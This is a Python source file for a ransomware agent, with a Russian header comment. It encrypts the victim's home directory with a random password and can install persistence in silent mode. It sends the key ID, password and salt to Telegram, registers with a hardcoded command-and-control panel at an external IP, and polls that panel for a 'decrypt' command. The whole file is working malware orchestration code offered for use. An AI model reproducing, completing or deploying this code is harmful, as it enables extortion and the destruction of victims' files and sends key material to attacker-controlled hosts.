# agent.py — связка ядра, персистентности и C2

import sys
import time
import json
import uuid
import socket
import secrets
import threading
from pathlib import Path

import requests

import core
import persist
import tg_notify

PANEL_URL = "http://062.182.72.72:8080"
AGENT_ID = str(uuid.uuid4())[:8]
HEARTBEAT_INTERVAL = 60
SHARED_SECRET = "change-me"
META_PATH = Path.home() / ".ws_meta.json"

REGISTERED = threading.Event()


def register(key_id: str) -> bool:
    try:
        r = requests.post(
            f"{PANEL_URL}/api/register",
            json={
                "agent_id": AGENT_ID,
                "host": socket.gethostname(),
                "key_id": key_id,
                "ts": int(time.time()),
            },
            headers={"X-Agent-Secret": SHARED_SECRET},
            timeout=10,
        )
        return r.status_code == 200
    except Exception:
        return False


def load_meta() -> dict | None:
    if not META_PATH.exists():
        return None
    try:
        return json.loads(META_PATH.read_text(encoding="utf-8"))
    except Exception:
        return None


def run_decrypt() -> None:
    meta = load_meta()
    if not meta:
        print("[agent] no meta, cannot decrypt")
        return
    ok = core.run_decryption(
        str(Path.home()),
        meta["password"],
        meta["salt"],
    )
    print(f"[agent] decrypt done: {ok}")


def heartbeat_once() -> None:
    try:
        r = requests.post(
            f"{PANEL_URL}/api/heartbeat",
            json={"agent_id": AGENT_ID, "ts": int(time.time())},
            headers={"X-Agent-Secret": SHARED_SECRET},
            timeout=10,
        )
        if r.status_code != 200:
            return
        data = r.json()
        cmd = data.get("cmd")
        if cmd == "decrypt":
            threading.Thread(target=run_decrypt, daemon=True).start()
        elif cmd == "ping":
            pass
    except Exception:
        pass


def heartbeat_loop() -> None:
    while True:
        heartbeat_once()
        if not REGISTERED.is_set() and load_meta() is not None:
            REGISTERED.set()
        time.sleep(HEARTBEAT_INTERVAL)


def main() -> None:
    if "--silent" in sys.argv:
        persist.persist()

    home = str(Path.home())
    password = secrets.token_urlsafe(32)
    meta = core.run_encryption(home, password)

    try:
        META_PATH.write_text(json.dumps(meta), encoding="utf-8")
    except Exception as e:
        print(f"[agent] meta write failed: {e}")

    tg_notify.send_to_tg(
        tg_notify.collect_meta(
            meta["key_id"], meta["password"], meta["salt"]
        )
    )

    if register(meta["key_id"]):
        REGISTERED.set()

    threading.Thread(target=heartbeat_loop, daemon=True).start()

    while True:
        time.sleep(3600)


if __name__ == "__main__":
    main()
